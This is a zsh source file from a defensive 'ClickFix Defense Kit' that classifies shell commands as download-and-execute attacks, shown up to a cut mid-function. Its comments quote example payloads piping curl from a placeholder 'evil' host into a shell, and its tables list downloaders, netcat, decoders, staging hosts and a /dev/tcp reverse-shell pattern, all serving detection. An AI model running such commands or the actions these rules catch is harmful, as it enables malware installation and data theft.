# clickfix-grammar.zsh — ClickFix Defense Kit — SHARED DETECTION GRAMMAR
# =============================================================================
# The single source of truth for "is this command a download-and-execute
# attack?". ShellGuard (execute-time) and ClipSentinel (copy-time) both source
# this file and use the same verdict rules.
#
# WHY THIS FILE EXISTS
# --------------------
# v0.1.0 matched a set of regexes against the raw command string. A red-team
# pass against that grammar passed 9 of 13 realistic ClickFix payloads,
# because a regex over an unparsed string cannot survive ordinary shell syntax:
#
#   curl "https://evil/x?a=1&b=2" | sh    the '&' broke a [^|;&]* run
#   curl https://evil/x | bash;           a trailing ';' broke ([[:space:]]|$)
#   curl https://evil/x | /bin/sh         a path prefix broke a bare literal
#   bash -c "$(curl -fsSL https://evil/x)"  no pipe-to-interpreter shape at all
#   curl -o /tmp/p https://evil/x; sh /tmp/p   download and exec in 2 statements
#
# The zsh lexer splits the buffer into words and operators without executing
# it. Rules follow simple pipelines, substitutions, and staged files. The
# classifier sees source text and cannot predict all shell behavior.
#
# TWO TIERS
# ---------
# 'block' demands a typed confirmation phrase. 'warn' shows the banner and
# takes a single Enter. The tier split exists because over-prompting is the #1
# reason a guard gets uninstalled, and an uninstalled guard catches nothing.
# Heuristics with real false-positive rates (two-step download, homoglyphs,
# hdiutil) live at 'warn'. Unambiguous attack shapes live at 'block'.
#
# DEFENSIVE USE ONLY. Reads the command line; no network, no logging of values.
# =============================================================================

[[ -n ${_CLICKFIX_GRAMMAR_LOADED:-} ]] && return 0
typeset -g _CLICKFIX_GRAMMAR_LOADED=1

# -----------------------------------------------------------------------------
# Command classification tables
# -----------------------------------------------------------------------------

# Anything that pulls bytes off the network.
typeset -ga CLICKFIX_DOWNLOADERS
CLICKFIX_DOWNLOADERS=(
  curl wget fetch nscurl aria2c httpie http https
  ftp tftp scp sftp rsync nc ncat netcat socat
)

# Anything that will execute what it is handed.
typeset -ga CLICKFIX_SHELLS=( sh bash zsh dash ksh csh tcsh fish ash )
typeset -ga CLICKFIX_INTERPRETERS
CLICKFIX_INTERPRETERS=(
  "${CLICKFIX_SHELLS[@]}"
  osascript python perl ruby node deno bun php
  tclsh lua Rscript pwsh powershell swift expect awk
)

# Anything that unwraps an obfuscated payload. base64 is only the best known.
typeset -ga CLICKFIX_DECODERS
CLICKFIX_DECODERS=(
  base64 xxd uudecode uncompress gunzip gzip zcat bunzip2 bzcat
  unxz xzcat zstd openssl tr rev od plutil
)

# Words that can sit in front of the real command word without changing it.
typeset -ga CLICKFIX_PREFIXES
CLICKFIX_PREFIXES=(
  sudo doas su command exec env nice nohup time stdbuf setsid
  caffeinate arch builtin xargs script timeout gtimeout busybox
)

# -----------------------------------------------------------------------------
# Trust data
# -----------------------------------------------------------------------------
# CLICKFIX_ALLOW_HOSTS holds SINGLE-TENANT installer endpoints only: hosts where
# the domain owner controls every byte served. A host where any member of the
# public can publish arbitrary content can NEVER be a trust anchor by hostname.
#
# v0.1.0 shipped raw.githubusercontent.com and raw.github.com here, which meant
# any attacker with a free GitHub account could stage a payload on a silently
# trusted host. Those are gone. GitHub raw is now trusted only via
# CLICKFIX_ALLOW_URL_PREFIXES, which matches host AND path prefix, so trust is
# scoped to specific upstream orgs.
typeset -ga CLICKFIX_ALLOW_HOSTS
: ${CLICKFIX_ALLOW_HOSTS:=}
if (( ${#CLICKFIX_ALLOW_HOSTS} == 0 )); then
  CLICKFIX_ALLOW_HOSTS=(
    sh.rustup.rs
    static.rust-lang.org
    get.docker.com
    install.python-poetry.org
    get.pnpm.io
    get.sdkman.io
    get.volta.sh
    deb.nodesource.com
    brew.sh
    bun.sh
    astral.sh
    deno.land
  )
fi

# Trust scoped to scheme+host+path-prefix. This is how a multi-tenant host can
# be trusted at all: only these upstream projects, not the whole domain.
typeset -ga CLICKFIX_ALLOW_URL_PREFIXES
: ${CLICKFIX_ALLOW_URL_PREFIXES:=}
if (( ${#CLICKFIX_ALLOW_URL_PREFIXES} == 0 )); then
  CLICKFIX_ALLOW_URL_PREFIXES=(
    raw.githubusercontent.com/ohmyzsh/
    raw.githubusercontent.com/Homebrew/
    raw.githubusercontent.com/nvm-sh/
    raw.githubusercontent.com/rbenv/
    raw.githubusercontent.com/pyenv/
    raw.githubusercontent.com/asdf-vm/
  )
fi

# Hosts that can never be allowlisted and that ESCALATE the warning text.
# These are the staging hosts current infostealer campaigns actually use.
typeset -ga CLICKFIX_HIGH_RISK_HOSTS
CLICKFIX_HIGH_RISK_HOSTS=(
  gist.githubusercontent.com objects.githubusercontent.com
  cdn.discordapp.com media.discordapp.net
  pastebin.com paste.ee hastebin.com termbin.com
  ipfs.io dweb.link cloudflare-ipfs.com
  t.me telegra.ph
  transfer.sh 0x0.st bashupload.com file.io anonfiles.com temp.sh
  ngrok.io ngrok-free.app trycloudflare.com
)

# Python -m modules that are data formatters, not code loaders. A pipe into one
# of these downgrades to 'warn' instead of 'block' so `curl api | python3 -m
# json.tool` does not train the user to ignore the guard.
typeset -ga CLICKFIX_SAFE_MODULES
CLICKFIX_SAFE_MODULES=( json.tool base64 csv this calendar tabnanny )

# -----------------------------------------------------------------------------
# Results (set by clickfix_check)
# -----------------------------------------------------------------------------
typeset -g  CLICKFIX_VERDICT=silent      # block | warn | silent
typeset -ga CLICKFIX_REASONS             # human-readable explanation lines
typeset -ga CLICKFIX_HOSTS               # every host seen in the buffer
typeset -g  CLICKFIX_HIGH_RISK=0         # 1 if a known staging host appeared

# Mask quotes and escapes for rules that inspect unquoted text.
_cfg_unquoted_text() {
  local s=$1 c q='' masked=''
  local -i i=1
  for (( i = 1; i <= ${#s}; i++ )); do
    c=${s[i]}
    if [[ $c == '\' && $q != "'" ]]; then
      masked+='  '
      (( i++ ))
    elif [[ -n $q ]]; then
      [[ $c == $q ]] && q=''
      masked+=' '
    elif [[ $c == ("'"|'"') ]]; then
      q=$c
      masked+=' '
    else
      masked+=$c
    fi
  done
  REPLY=$masked
}

# =============================================================================
# NORMALIZATION
# =============================================================================

# Find the effective command in an already-lexed stage. REPLY is its index.
_cfg_command_index() {
  local -a words=( "$@" )
  local -i i=1
  local word prefix option
  while (( i <= ${#words} )); do
    word=${(Q)words[i]}
    if [[ ${words[i]} == [A-Za-z_][A-Za-z0-9_]#=* ]]; then
      assignments+=( "${words[i]}" )
      (( i++ ))
      continue
    fi
    prefix=${word:t}
    if (( ! ${CLICKFIX_PREFIXES[(Ie)$prefix]} )); then
      break
    fi
    (( i++ ))
    [[ $prefix == xargs ]] && via_xargs=1
    while [[ ${(Q)words[i]} == -?* ]]; do
      option=${(Q)words[i]}
      (( i++ ))
      case "$prefix:$option" in
        (*:--) break ;;
        (*:-u|*:-g|*:-U|*:--user|*:--group|sudo:-p|sudo:--prompt|sudo:-C|sudo:-R|sudo:-D|nice:-n|nice:--adjustment|timeout:-k|timeout:--kill-after|timeout:-s|timeout:--signal|gtimeout:-k|gtimeout:--kill-after|gtimeout:-s|gtimeout:--signal|env:-S)
          (( i++ ));;
        (xargs:-I|xargs:--replace)
          xargs_replace=${(Q)words[i]}; (( i++ ));;
        (xargs:-I?*) xargs_replace=${option#-I} ;;
        (xargs:--replace=*) xargs_replace=${option#*=} ;;
        (xargs:-E|xargs:-L|xargs:-n|xargs:-P|xargs:-s|xargs:-d|xargs:-a)
          (( i++ ));;
      esac
    done
    [[ $prefix == (timeout|gtimeout) ]] && (( i++ ))
  done
  REPLY=$i
}

_cfg_is_downloader() { (( ${CLICKFIX_DOWNLOADERS[(Ie)$1]} )) }
_cfg_is_decoder()    { (( ${CLICKFIX_DECODERS[(Ie)$1]} )) }

_cfg_is_interpreter() {
  (( ${CLICKFIX_INTERPRETERS[(Ie)$1]} )) && return 0
  local family=${1%%[0-9.]*}
  [[ $family == (python|perl|ruby|node|php) && ${1#$family} == [0-9.]## ]] &&
    (( ${CLICKFIX_INTERPRETERS[(Ie)$family]} ))
}

# =============================================================================
# URL / TRUST
# =============================================================================

# _cfg_urls <buffer> — every http(s) URL, one per line.
_cfg_urls() {
  emulate -L zsh
  setopt local_options no_glob
  print -r -- "$1" | grep -oE 'https?://[^[:space:]"'\''`)<>]+' 2>/dev/null
}

# _cfg_host <url> — bare lowercase hostname, userinfo/port/path stripped.
# The userinfo strip matters: https://sh.rustup.rs@evil.tld/x must resolve to
# evil.tld, which is where the request actually goes.
_cfg_host() {
  emulate -L zsh
  local u=${1#http://}; u=${u#https://}
  u=${u%%[/?#]*}      # isolate the authority before stripping userinfo
  u=${u##*@}
  u=${u%%:*}          # strip port
  print -r -- "${(L)u}"
}

# _cfg_url_trusted <url>
# Exact host match against single-tenant installers, or host+path-prefix match.
# There is deliberately NO wildcard-subdomain rule: *.host trust was how
# v0.1.0 blanket-trusted a multi-tenant domain.
_cfg_url_trusted() {
  emulate -L zsh
  local url=$1
  [[ $url == https://* ]] || return 1
  local host=$(_cfg_host "$url")
  local endpoint=${url#https://}
  local urlpath=${endpoint#${endpoint%%[/?#]*}}
  urlpath=${urlpath%%[?#]*}

  local a
  for a in $CLICKFIX_ALLOW_HOSTS; do
    [[ $host == ${(L)a} ]] && return 0
  done
  if [[ $urlpath != *('%'|'/../'|'/./')* && $urlpath != *('/..'|'/.') ]]; then
    for a in $CLICKFIX_ALLOW_URL_PREFIXES; do
      [[ $host${(L)urlpath} == ${(L)a}* ]] && return 0
    done
  fi
  return 1
}

# _cfg_all_urls_trusted <buffer>
# True only if there is at least one URL and every one of them is trusted.
_cfg_all_urls_trusted() {
  emulate -L zsh
  local -a urls
  urls=( ${(f)"$(_cfg_urls "$1")"} )
  (( ${#urls} == 0 )) && return 1
  local u
  for u in $urls; do
    [[ -z $u ]] && continue
    _cfg_url_trusted "$u" || return 1
  done
  return 0
}

# =============================================================================
# DISPLAY SAFETY
# =============================================================================
# The buffer is attacker-controlled. Printing it raw lets a payload emit ANSI
# to scroll the warning off screen or paint a fake confirmation line into the
# kit's own banner. Strip C0/C1 controls and zero-width/bidi codepoints, and
# cap the height.
clickfix_sanitize_for_display() {
  emulate -L zsh
  setopt local_options no_glob
  local s=$1
  local -i maxlines=${2:-12}
  s=${s//[$'\x00'-$'\x08'$'\x0b'-$'\x1f'$'\x7f']/'?'}
  s=${s//$'\u200b'/'<ZWSP>'}
  s=${s//$'\u200c'/'<ZWNJ>'}
  s=${s//$'\u200d'/'<ZWJ>'}
  s=${s//$'\ufeff'/'<BOM>'}
  s=${s//$'\u202f'/'<NNBSP>'}
  local -a lines
  lines=( ${(f)s} )
  if (( ${#lines} > maxlines )); then
    local -i extra=$(( ${#lines} - maxlines ))
    s="${(F)lines[1,$maxlines]}"$'\n'"    ... (truncated, $extra more line(s))"
  fi
  print -r -- "$s"
}

# =============================================================================
# RULES
# =============================================================================
# Verdicts escalate: silent -> warn -> block. Reasons carry a waivability flag,
# because the trusted-host allowlist must only ever waive the plain
# "download and run an installer" shape. It must NEVER waive osascript,
# /dev/tcp, quarantine stripping, or an obfuscated decoder — v0.1.0 applied the
# allowlist uniformly after all patterns, which silently waived its own
# always-hostile osascript rule.

_cfg_raise() {
  # _cfg_raise <tier> <waivable 0|1> <reason text>
  local tier=$1 waivable=$2 text=$3
  (( waivable )) || _cfg_waivable_only=0
  CLICKFIX_REASONS+=( "$text" )
  if [[ $tier == block ]]; then
    CLICKFIX_VERDICT=block
  elif [[ $tier == warn && $CLICKFIX_VERDICT != block ]]; then
    CLICKFIX_VERDICT=warn
  fi
}

_cfg_inline_rules() {
  local cw=$1 stage=$2 d p
  local -i netp=0 execp=0
  if [[ $stage == *(-c|-e|--eval|--exec)[[:space:]]* ]]; then
    # RULE H — inline program with BOTH a network primitive and an exec
    # primitive. v0.1.0 fired on either one alone, so
    # `python3 -c "import os; os.system(1)"` was flagged with no network
    # involved at all. Requiring both kills that false positive.
    for p in urllib urlopen 'requests.get' http socket 'open-uri' 'Net::HTTP' 'child_process' fetch; do
      [[ $stage == *"$p"* ]] && netp=1
    done
    for p in 'exec(' 'eval(' 'os.system' 'system(' subprocess popen spawn '`'; do
      [[ $stage == *"$p"* ]] && execp=1
    done
    (( netp && execp )) && _cfg_raise block 1 "Inline ${cw} program both fetches from the network and executes what it fetched."

  fi

  # RULE E — AppleScript shelling out to a downloader. AMOS uses
  # osascript for the fake password dialog, and the applescript:// deep
  # link opens Script Editor pre-filled with exactly this shape.
  if [[ $cw == osascript ]]; then
    if [[ $stage == *'do shell script'* ]]; then
      for d in $CLICKFIX_DOWNLOADERS; do
        if [[ $stage == *"$d"* ]]; then
          _cfg_raise block 0 "AppleScript that shells out to ${d} — infostealers use osascript to run payloads and to pop a FAKE password prompt."
          break
        fi
      done
    fi
  fi

  # A shell's quoted -c argument is code, not prose: a /dev/tcp inside
  # it is a reverse shell, whereas the same bytes quoted as an argument
  # to git or echo are just text. This is why the whole-buffer rule F2
  # only looks at UNQUOTED text and this one looks inside the quotes.
  if [[ $stage =~ '/dev/(tcp|udp)/[0-9a-zA-Z._-]+/[0-9]+' ]]; then
    _cfg_raise block 0 "Opens a raw network socket via /dev/tcp inside a ${cw} program — this is a reverse-shell shape."
  fi

}

_cfg_subshell() {
  local -A download_vars=( "${(@kv)download_vars}" )
  local -A download_files=( "${(@kv)download_files}" )
  local -A clone_dirs=( "${(@kv)clone_dirs}" )
  local -A venv_dirs=( "${(@kv)venv_dirs}" )
  local scan_dir=$scan_dir
  _cfg_walk "$@"
}

# Encode the body as one word and retain whether its delimiter was unquoted.
_cfg_heredoc_word() {
  REPLY=${(qq)2}
  [[ $1 == "${(Q)1}" ]] && REPLY=+$REPLY
}

# On the heredoc-aware pass, keep completed bodies out of the surrounding
# token stream. Their literal text is code for shell stdin, and an unquoted
# delimiter also permits expansions. The full pass uses zsh's lexer as is.
_cfg_lex() {
  local code=$1 chunk='' line body='' delimiter operator
  local -a header documents
  local -i i doc=1 heredoc_candidate=0
  lexed=()
  if [[ $code == *'<<'*$'\n'* ]]; then
    heredoc_candidate=1
    saw_heredoc=1
  fi
  if (( ! mask_heredocs || ! heredoc_candidate )); then
    lexed=( "${(@Z+C+)code}" )
    return
  fi

  for line in "${(@f)code}"; do
    if (( doc <= $#documents )); then
      i=$documents[doc]
      operator=$header[i-1]
      delimiter=${(Q)header[i]}
      [[ $operator == *- ]] && line=${line##$'\t'#}
      if [[ $line == "$delimiter" ]]; then
        _cfg_heredoc_word "$header[i]" "$body"
        header[i]=$REPLY
        body=''
        (( doc++ ))
        if (( doc > $#documents )); then
          lexed+=( "${header[@]}" )
          documents=()
          doc=1
        fi
      else
        body+="$line"$'\n'
      fi
      continue
    fi

    chunk+="$line"$'\n'
    [[ $chunk == *'<<'* ]] || continue
    header=( "${(@Z+C+)chunk}" )
    [[ $header[-1] == ';' ]] || continue
    for (( i = 1; i < $#header - 1; i++ )); do
      if [[ $header[i] == [0-9]#('<<'|'<<-') ]]; then
        (( i++ ))
        documents+=( "$i" )
      fi
    done
    if (( ! $#documents )); then
      lexed+=( "${header[@]}" )
    fi
    chunk=''
  done

  if (( doc <= $#documents )); then
    # Keep the unfinished body for stdin and expansion checks, and also scan
    # its lines as source. Lex them independently so an apostrophe in body
    # text cannot absorb the rest of an unfinished interactive buffer.
    i=$documents[doc]
    _cfg_heredoc_word "$header[i]" "$body"
    header[i]=$REPLY
    for (( doc++; doc <= $#documents; doc++ )); do
      header[documents[doc]]="''"
    done
    lexed+=( "${header[@]}" )
    for line in "${(@f)body}"; do
      lexed+=( "${(@Z+C+)line}" ';' )
    done
  fi
  lexed+=( "${(@Z+C+)chunk}" )
}

_cfg_walk_code() {
  local code=$1
  local -i depth=$2 input_flow=$3
  local -a lexed
  shift 3
  if (( $# )); then
    # Command-prefix assignments affect nested code after outer expansion.
    local -A download_vars=( "${(@kv)download_vars}" )
    _cfg_assign $depth "$@"
  fi
  _cfg_lex "$code"
  _cfg_subshell $(( depth + 1 )) $input_flow "${lexed[@]}"
}

# Find the closing delimiter of a substitution, respecting nested parentheses
# and quotes. The body itself is tokenized by zsh, never evaluated.
_cfg_substitution_end() {
  local word=$1 char close
  local -i pos=$2
  local -a closers=( "$3" )
  REPLY=0
  for (( pos++; pos <= ${#word}; pos++ )); do
    char=${word[pos]}
    close=${closers[-1]}
    if [[ $char == $close ]]; then
      closers[-1]=()
      if (( ! ${#closers} )); then
        REPLY=$pos
        return
      fi
    elif [[ $close == "'" ]]; then
      continue
    elif [[ $char == '\' ]]; then
      (( pos++ ))
    elif [[ $close == '`' ]]; then
      continue
    elif [[ $char == '$' && ${word[pos+1]} == '(' ]]; then
      closers+=( ')' )
      (( pos++ ))
    elif [[ $char == '`' || $close == ')' && $char == ("'"|'"') ]]; then
      closers+=( "$char" )
    elif [[ $close == ')' && $char == '(' ]]; then
      closers+=( ')' )
    fi
  done
}

# Stream flags are download (1), decode (2), and a printed download (4).
# Track expansions inside larger words as well as whole-word substitutions.
_cfg_word_flow() {
  local word=$1 char quote='' name rest close rendered=''
  local -i depth=$2 processes=${3:-0} render=${4:-0} heredoc=${5:-0}
  local -i pos start end flow=0 value expansion cursor=1
  REPLY=0
  (( render )) && REPLY=$word
  if [[ $word == *"$inline_mark"* ]]; then
    [[ $word == *"${inline_mark}1"* ]] && (( flow |= 1 ))
    [[ $word == *"${inline_mark}2"* ]] && (( flow |= 2 ))
    [[ $word == *"${inline_mark}4"* ]] && (( flow |= 4 ))
    (( render )) || REPLY=$flow
  fi
  [[ $word == *('$'|'`')* || $processes == 1 && $word == ('<('*|'=('*) ]] || return 0
  for (( pos = 1; pos <= ${#word}; pos++ )); do
    char=${word[pos]}
    expansion=$pos
    value=0
    if (( ! heredoc )) && [[ $char == $quote ]]; then
      quote=''
    elif [[ $quote == "'" ]]; then
      continue
    elif [[ $char == '\' ]]; then
      (( pos++ ))
    elif (( ! heredoc )) && [[ -z $quote && $char == ("'"|'"') ]]; then
      quote=$char
    elif [[ $char == '`' || $char == '$' && ${word[pos+1]} == '(' ||
            $processes == 1 && $pos == 1 && $word == ('<('*|'=('*) ]]; then
      if [[ $char == '`' ]]; then
        close='`'
        start=$pos
      else
        close=')'
        start=$(( pos + 1 ))
      fi
      _cfg_substitution_end "$word" $start "$close"
      end=$REPLY
      if (( end )); then
        _cfg_walk_code "${word[start+1,end-1]}" $depth 0
        value=$REPLY
        pos=$end
      fi
    elif [[ $char == '$' ]]; then
      rest=${word[pos+1,-1]}
      if [[ $rest == '{'[A-Za-z_][A-Za-z0-9_]#'}'* ]]; then
        name=${rest#\{}
        name=${name%%\}*}
        (( pos += ${#name} + 2 ))
      else
        name=${rest%%[^A-Za-z0-9_]*}
        [[ $name == [A-Za-z_]* ]] || continue
        (( pos += ${#name} ))
      fi
      value=${download_vars[$name]:-0}
    fi
    (( flow |= value ))
    if (( render && value )); then
      rendered+=${word[cursor,expansion-1]}
      (( value & 1 )) && rendered+="${inline_mark}1"
      (( value & 2 )) && rendered+="${inline_mark}2"
      (( value & 4 )) && rendered+="${inline_mark}4"
      cursor=$(( pos + 1 ))
    fi
  done
  if (( render )); then
    REPLY=$rendered${word[cursor,-1]}
  else
    REPLY=$flow
  fi
}

# Expand only the taint markers, then re-lex the resulting program. This
# keeps outer expansion distinct from child assignments and child quoting.
_cfg_shell_program() {
  local inline_reason=$1 raw
  local -i depth=$2 input_flow=$3
  local -a program
  shift 3
  for raw in "$@"; do
    _cfg_word_flow "$raw" $depth 0 1
    program+=( "${(Q)REPLY}" )
  done
  _cfg_walk_code "${(j: :)program}" $depth $input_flow "${assignments[@]}"
}

_cfg_assign() {
  local raw name
  local -i depth=$1
  shift
  for raw in "$@"; do
    [[ $raw == [A-Za-z_][A-Za-z0-9_]#=* ]] || continue
    name=${raw%%=*}
    _cfg_word_flow "${raw#*=}" $depth
    # Network bytes read back from a variable keep their separate stream bit.
    download_vars[$name]=$(( (REPLY & 2) | ((REPLY & 5) ? 4 : 0) ))
  done
}

_cfg_block_flow() {
  local -i flow=$1
  (( flow )) || return 0
  _cfg_raise block $(( !(flow & 2) )) "$2"
}

# Lexically resolve a literal path in the directory reached by earlier cd
# commands. :a normalizes dot components without following symlinks.
_cfg_path() {
  local file=$1
  case $file in
    (''|'-'|*('$'|'`'|'*'|'?'|'['|'{'|'~'|'<'|'>')*) return 1 ;;
  esac
  if [[ $file != /* ]]; then
    [[ -n $scan_dir ]] || return 1
    file=$scan_dir/$file
  fi
  REPLY=${file:a}
}

# Match paths spelled with parameters or tildes without expanding either.
# Keep them out of the literal directory model used for cd and clone.
_cfg_file_key() {
  local file=$1
  if [[ $file == *('$'|'~')* && $file != *('`'|'$('|'<'|'>')* ]]; then
    case $file in
      (/*|'~'*) REPLY=$file ;;
      (*) REPLY=$scan_dir/${file#./} ;;
    esac
  else
    _cfg_path "$file"
  fi
}

_cfg_git_clone() {
  local -a operands
  local word repo dest
  while (( $# )); do
    word=${(Q)1}
    shift
    case $word in
      (--) operands+=( "${(@Q)@}" ); break ;;
      (-b|--branch|--revision|--depth|--shallow-since|--shallow-exclude|--filter|--reference|--reference-if-able|-o|--origin|-u|--upload-pack|-c|--config|-j|--jobs|--separate-git-dir|--template|--server-option)
        (( $# )) || return 0
        shift ;;
      (-*) ;;
      (*) operands+=( "$word" ) ;;
    esac
  done
  repo=${operands[1]}
  [[ $repo == *://* || $repo == [^/:]##:* ]] || return 0
  [[ $repo != file://* ]] || return 0
  repo=${repo%/}
  dest=${repo##*[/:]}
  dest=${operands[2]:-${dest%.git}}
  _cfg_path "$dest" && clone_dirs[$REPLY]=1
}

_cfg_file_run() {
  local file=$1
  local -i runs_code=${2:-1}
  local dir
  if _cfg_file_key "$file" && (( ${+download_files[$REPLY]} )); then
    _cfg_raise warn 1 "Downloads a file and then runs it in a separate command — the two halves of a download-and-execute attack, split up."
    return
  fi
  if (( runs_code )) && _cfg_path "$file"; then
    # A venv creator made these entry points during this submission.
    dir=${REPLY:h:h}
    if [[ ${REPLY:h:t} == bin && ${REPLY:t} == (activate|activate.csh|activate.fish|Activate.ps1|pip|pip[0-9.]##|python|python[0-9.]##) ]] &&
       (( ${+venv_dirs[$dir]} )); then
      return 0
    fi
    for dir in "${(@k)clone_dirs}"; do
      if [[ $REPLY == "$dir/"* ]]; then
        _cfg_raise warn 0 "Clones a Git repository and runs a file from the checkout."
        return
      fi
    done
  fi
}

_cfg_make_venv() {
  local creator=$1 dir
  local -a paths
  local -i options=1
  shift
  while (( $# )); do
    dir=${(Q)1}
    shift
    if (( options )); then
      case $dir in
        (--) options=0; continue ;;
        (-h|--help|-V|--version) return ;;
        (-C|--directory|--directory=*) return ;;
        (-p|--python|--prompt|--link-mode|--cache-dir|--project|--config-file|--color|\
         --index|--default-index|-i|--index-url|--extra-index-url|-f|--find-links|\
         --index-strategy|--keyring-provider|--exclude-newer|--refresh-package|--allow-insecure-host|\
         --discovery|--creator|--seeder|--activators|--app-data|--pip|--setuptools|--wheel|--extra-search-dir)
          (( $# )) || return
          shift; continue ;;
        (-*) continue ;;
      esac
    fi
    paths+=( "$dir" )
  done
  [[ $creator == uv ]] && (( ! $#paths )) && paths=( .venv )
  [[ $creator == python ]] || (( $#paths == 1 )) || return
  for dir in "${paths[@]}"; do
    _cfg_path "$dir" && venv_dirs[$REPLY]=1
  done
}

# Identify output destinations and check whether a trusted-installer waiver
# can rely on literal URLs. Unknown options and operands can affect the origin.
_cfg_download() {
  local cw=$1 raw word url='' directory=''
  shift
  local -i options=1 remote_name=0
  [[ $cw == wget ]] && remote_name=1
  while (( $# )); do
    raw=$1
    word=${(Q)raw}
    shift
    if (( options )); then
      case "$cw:$word" in
        (*:--) options=0; continue ;;
        (curl:--output|curl:-[A-Za-z]#o|wget:-[A-Za-z]#O|wget:--output-document|fetch:-o|nscurl:-o|aria2c:-o|aria2c:--out)
          (( $# )) || { _cfg_waivable_only=0; break; }
          output=$1; shift; continue ;;
        (curl:--output=*|wget:--output-document=*|aria2c:--out=*)
          output=${raw#*=}; continue ;;
        (curl:-[A-Za-z]#o?*|wget:-[A-Za-z]#O?*)
          output=${raw#-[A-Za-z]#[oO]}; continue ;;
        (curl:--remote-name|curl:-[fqsSLvNg46]#O[fqsSLvNg46]#)
          remote_name=1; continue ;;
        (wget:-P|wget:--directory-prefix)
          (( $# )) || { _cfg_waivable_only=0; break; }
          directory=${(Q)1}; shift; continue ;;
        (wget:-P?*) directory=${word#-P}; continue ;;
        (wget:--directory-prefix=*) directory=${word#*=}; continue ;;
        (curl:--url)
          (( $# )) || { _cfg_waivable_only=0; break; }
          raw=$1; word=${(Q)raw}; shift ;;
        (curl:--url=*) word=${word#*=} ;;
        (curl:--proto|curl:--proto-redir|curl:--tls-max|curl:--retry|curl:--max-time|curl:-m|curl:--connect-timeout|curl:--header|curl:--user-agent|curl:-H|curl:-A)
          (( $# )) || { _cfg_waivable_only=0; break; }
          shift; continue ;;
        (curl:--proto=*|curl:--proto-redir=*|curl:--tls-max=*|curl:--tlsv1.[0-3]|curl:--retry=*|curl:--max-time=*|curl:-m[0-9.]##|curl:--compressed|curl:--silent|curl:--show-error|curl:--fail|curl:--fail-with-body|curl:--location|curl:-[fqsSLvNg46]##|wget:-[qnv]##)
          continue ;;
      esac
    fi
    [[ $word == (https://*|http://*) ]] && url=$word
    if [[ $word != https://* || $word == *('$'|'`'|'{'|'}'|'['|']'|'*')* ]]; then
      _cfg_waivable_only=0
    fi
  done
  [[ -n $url ]] || _cfg_waivable_only=0
  if (( remote_name )) && [[ -z $output ]]; then
    url=${url%%[?#]*}
    if [[ ${url#*://} == */?* && $url != */ ]]; then
      word=${directory:+$directory/}${url:t}
      output=${(q)word}
    fi
  fi
}

# Send parsed words and redirections to the caller's words, input, and output.
_cfg_redirections() {
  local -a tokens=( "$@" )
  local raw
  local -i i

  # Quoted operator lookalikes remain ordinary arguments. Only fd 0/1 (or an
  # implicit fd) carry program bytes here.
  for (( i = 1; i <= ${#tokens}; i++ )); do
    raw=${tokens[i]}
    case $raw in
      ('<'|'0<'|'<<<'|'0<<<')
        input=${tokens[++i]}
        [[ $raw == *'<<<' ]] && input="<<<$input"
        ;;
      ('<<'|'0<<'|'<<-'|'0<<-')
        input="<<${tokens[++i]}"
        ;;
      ('>'|'1>'|'>>'|'1>>'|'>|'|'>!'|'>&'|'&>')
        output=${tokens[++i]}
        [[ $raw == '>&' && $output == ([0-9]##|-) ]] && output=''
        ;;
      ([0-9]#('<'|'>'|'<<'|'<<-'|'<<<'|'>>'|'>&'|'<&'|'<>'|'>|'))
        (( i++ ))
        ;;
      (*) words+=( "$raw" ) ;;
    esac
  done
}

_cfg_stage() {
  local -i depth=$1 incoming=$2
  shift 2
  local -a words args assignments
  local raw word cw input='' output='' script='' mode=stdin tier xargs_replace='' heredoc=''
  local -i index i flow=0 from_net=0 is_shell=0 is_interp=0 options=1 stdin_code=0 via_xargs=0 code_input=0
  local -i heredoc_flow=0

  REPLY=0
  _cfg_redirections "$@"
  if (( mask_heredocs )) && [[ $input == '<<+'* ]]; then
    heredoc=${input#<<+}
    _cfg_word_flow "${(Q)heredoc}" $depth 0 0 1
    heredoc_flow=$REPLY
  elif (( mask_heredocs )) && [[ $input == "<<'"* ]]; then
    heredoc=${input#<<}
  fi
  (( ${#words} )) || return 0
  _cfg_command_index "${words[@]}"
  index=$REPLY
  if (( index > ${#words} )); then
    (( ${#assignments} == ${#words} )) && _cfg_assign $depth "${assignments[@]}"
    REPLY=0
    return 0
  fi

  raw=${words[index]}
  word=${(Q)raw}
  cw=${word:t}
  args=( "${(@)words[index+1,-1]}" )
  case $cw in
    (export|local|typeset|readonly|declare)
      _cfg_assign $depth "${args[@]}"
      REPLY=0
      return 0 ;;
  esac
  _cfg_is_downloader "$cw" && from_net=1
  _cfg_is_interpreter "$cw" && is_interp=1
  (( ${CLICKFIX_SHELLS[(Ie)$cw]} )) && is_shell=1
  if [[ $raw == ('$SHELL'|'"$SHELL"'|'${SHELL}'|'"${SHELL}"'|'${SHELL:'*'}'|'"${SHELL:'*'}"') ]]; then
    is_shell=1
    is_interp=1
  fi

  # A shell with a script operand usually gets code from the operand.
  if (( is_interp )) || [[ $cw == (source|.) ]]; then
    for (( i = 1; i <= ${#args}; i++ )); do
      word=${(Q)args[i]}
      if (( options )); then
        case $word in
          (--) options=0; continue ;;
          (-o|+o|-O|+O|--rcfile|--init-file) (( i++ )); continue ;;
          (-m) mode=module; break ;;
          (-c|--eval|--exec)
            mode=inline
            (( is_shell )) && continue
            script=${args[i+1]}; break ;;
          (-e)
            (( is_shell )) && continue
            mode=inline; script=${args[i+1]}; break ;;
          (-[A-Za-z]##)
            if (( is_shell )); then
              [[ $word == *n* ]] && { mode=check; break; }
              [[ $word == *c* ]] && mode=inline
              [[ $word == *[oO] ]] && (( i++ ))
              [[ $word == *s* && $mode != inline ]] && break
            fi
            continue ;;
          (-?*) continue ;;
        esac
      fi
      if [[ $mode != inline ]]; then
        [[ $word == '-' && $cw != (source|.) ]] && break
        if [[ $word == (/dev/stdin|/dev/fd/0|/proc/self/fd/0) || ${args[i]} == ("'"|'"') ]]; then
          break
        fi
        mode=file
      fi
      script=${args[i]}
      break
    done
  fi

  if [[ $mode == stdin && $cw != (source|.) ]] && (( is_interp )); then
    stdin_code=1
  elif [[ $cw == (source|.) && $word == (/dev/stdin|/dev/fd/0|/proc/self/fd/0) ]]; then
    stdin_code=1
  fi
  if (( incoming && via_xargs && is_interp )); then
    if [[ -z $script && $mode == (stdin|inline) ||
          -n $xargs_replace && ${(Q)script} == *"$xargs_replace"* ]]; then
      _cfg_block_flow $incoming "Substitutes streamed content into a program operand with xargs."
    fi
  elif (( incoming )) && [[ -z $input ]] &&
       { (( stdin_code )) || { (( is_interp && ! is_shell )) && [[ $mode != check ]]; }; }; then
    tier=block
